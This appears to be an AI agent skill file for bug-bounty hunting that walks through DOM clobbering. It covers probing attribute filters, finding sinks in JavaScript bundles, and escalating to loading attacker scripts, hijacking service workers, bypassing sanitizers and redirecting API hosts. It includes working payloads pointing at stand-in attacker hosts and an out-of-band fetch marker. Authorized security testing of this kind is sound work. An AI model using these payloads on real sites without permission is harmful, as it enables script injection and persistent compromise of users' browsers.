---
name: dom-clobbering-hunt
description: "Use when HTML injection survives but script does not."
version: 1.0.0
author: Hermes Agent
license: MIT
platforms: [linux, macos, windows]
metadata:
  hermes:
    tags: [BugBounty, WebAPI, DOMClobbering, XSS, ClientSide]
    related_skills: [cspt-client-side-path-hunt, browser-poc-verification, web-api-bounty-hunt]
---

# DOM clobbering hunt

Owns one primitive: HTML injection where `id` or `name` survives a filter, used
to change what page JavaScript reads. The deliverable is a clobbered value that
produces script execution, a filter bypass, or a security-relevant state change,
not a page that merely looks different.

## When to Use

- HTML injection works but `<script>` and `on*` handlers are stripped.
- The filter allows `id` or `name`, or keeps them on some elements.
- Page JS resolves a global (`window.X`, `document.X`, bare `X`), a form
  property (`form.X`), or `document.getElementById` / `querySelector`.
- A service worker is registered with a value derived from the DOM or query
  string, or `importScripts` takes a host from a DOM value.
- Not for pure CSS injection or CSPT path control; those have their own skills.

## Procedure

### 1. Prove the injection and the attribute policy

Send one probe per shape and read the result in the page console:

```html
<a id=probe></a>
<form id=probe><input name=url value=/x></form>
<img name=probe src=x>
<html id=probe>text</html>
```

```js
typeof window.probe; window.probe && window.probe.tagName; String(window.probe)
```

Tested in Chromium, 2026 (full outputs in `references/tested-payloads.md`):

| Payload | Read | Result |
|---------|------|--------|
| `<a id=obj></a><a id=obj name=url href=//evil/x.js>` | `window.obj` | HTMLCollection, length 2 |
| same | `String(window.obj.url)` | `https://evil/x.js` over HTTP |
| `<form id=cfg><input name=url value=/x></form>` | `cfg.url` | INPUT element, `.value` is `/x` |
| same | `String(cfg.url)` | `[object HTMLInputElement]` |
| `<form id=attrs><input name=attributes>` | `attrs.attributes` | INPUT, not NamedNodeMap, `.length` undefined |
| `<html id=cdnDomain>clobbered</html>` | `getElementById('cdnDomain')` | the injected HTML element |
| `<html class=target>clobbered</html>` | `querySelector('.target')` | the injected HTML element |
| `<img name=config>` | `window.config` | IMG element |
| `<form id=x><input type=radio name=y>...` | `x.y` | RadioNodeList, length 2 |

Two consequences drive payload choice:

- An anchor stringifies to its href, so a sink that concatenates `obj.url`
  receives the attacker URL. An input stringifies to `[object
  HTMLInputElement]`, so it only works when the sink reads `.value`.
- `<html>` and `<body>` clobber `getElementById` and `querySelector`, but the
  returned element wraps the document, so `innerText` includes other visible
  text. Hide the original and sibling text with CSS, as the PortSwigger example
  does (`p{display:none}`). Only `innerText` respects that hiding; `textContent`
  still includes the hidden original and the style text, so a sink that reads
  `textContent` is not clobberable this way.

### 2. Find a sink in the bundle

Grep the downloaded bundles for the source and sink patterns:

```text
window\.[A-Za-z_$]+ *\|\|        document\.[A-Za-z_$]+
getElementById\(                 querySelector\(
currentScript                    serviceWorker\.register
importScripts                    \.src *=
\.href *=                        \.innerText
\.value                          \.dataset
```

A candidate is a source that resolves a named global plus a sink that uses it as
a URL, host, config object, or filter input. Confirm the source is read before
the sink runs, and that the injected element can appear before it in the DOM.

### 3. Match the payload to the sink shape

- String URL at `obj.url`: anchor collection.
  `<a id=obj><a id=obj name=url href=//attacker/x.js>`
- Value at `cfg.url.value`: form input.
  `<form id=cfg><input name=url value=//attacker/x.js>`
- Filter reads `element.attributes.length`: clobber it. Put the handler on the
  form, not on the input that shadows `attributes`.
  `<form id=attrs onclick=alert(1)><input name=attributes></form>`
  The filter sees the form, but `form.attributes` is the input, whose `length`
  is undefined, so the loop never removes the handler. A simulated filter in the
  local test left `onclick` on the form.
- `getElementById('id')` result: inject `<html id=id>` or `<body id=id>`, put the
  value inside, and hide other text with CSS.
- `querySelector('.class')` result: inject `<html class=class>` the same way.
- Truthiness check `if (window.flag)`: any element with that id is truthy, even
  empty. This flips feature flags and debug paths.
- `.length` checks: a two-anchor collection has length 2; an input named
  `attributes` has no length, so `i < x.length` is false.

### 4. Escalate

- Script URL: `script.src = cfg.url` loads attacker JS. Check `script-src`; if
  CSP blocks the host, look for an allowed JSONP endpoint or a same-origin
  upload.
- Service worker: control the host passed to `serviceWorker.register()` or
  `importScripts()`. A successful hijack is persistent and bypasses page CSP.
  Requirements: registration is reachable from the injection point, the SW
  script host is attacker-controlled, and the scope allows it.
- Sanitizer bypass: clobber `attributes` so the filter skips the element, then
  inject an event handler. This is the classic filter bypass, not XSS by itself.
- Config redirection: clobber `window.config.apiHost` to send API calls to an
  attacker host, or to enable a debug flag. Prove data flow, not just the value.

### 5. Prove impact

- Execution marker: `fetch('//<oob>/domc')` or `alert(document.domain)`.
- Service worker: show the new registration in DevTools, a modified cached
  response, and persistence after reload.
- Stored injection: two accounts, attacker writes, victim views, marker fires.
- Stop at proof. Do not widen to other users.

## Pitfalls

- Named-property behavior differs between Chrome, Firefox, and Safari. Test the
  target browser, not only your local one.
- `id` creates a global for any element; `name` works on form controls, `img`,
  `a`, `object`, and similar. A `name` on a `div` does nothing.
- Duplicate ids create an HTMLCollection, and order decides which element a
  named property resolves to.
- `<html>`/`<body>` injection may be reparented by the parser. Verify the DOM
  with `getElementById`, not the source string.
- A clobbered element is not a string. Sinks that concatenate may receive
  `[object HTMLInputElement]`; only anchors stringify to their href.
- DOMPurify and framework sanitizers change per version. Test the exact version;
  do not assume a bypass from an old advisory.
- CSP can block the loaded script or the worker. Check `script-src` and
  `worker-src` before building the chain.
- A layout change or a clobbered config value is not a finding. Prove script
  execution, a filter bypass that yields one, or a security-relevant state
  change.
- The injection may be normalized (lowercased, reordered). Read the live DOM,
  then rebuild the payload from what survived.

## Evidence

Keep the injection request, the DOM snapshot showing the clobbered property, the
sink code (file and line if available), the generated request or script load,
the OOB hit or marker, and the browser version. State severity as a claim until
the program rates it.

## References

- [references/tested-payloads.md](references/tested-payloads.md)
- PortSwigger, DOM clobbering
- PortSwigger Research, Hijacking service workers via DOM Clobbering
- domclob.xyz, clobbering wiki, payload generator, and TheThing detector
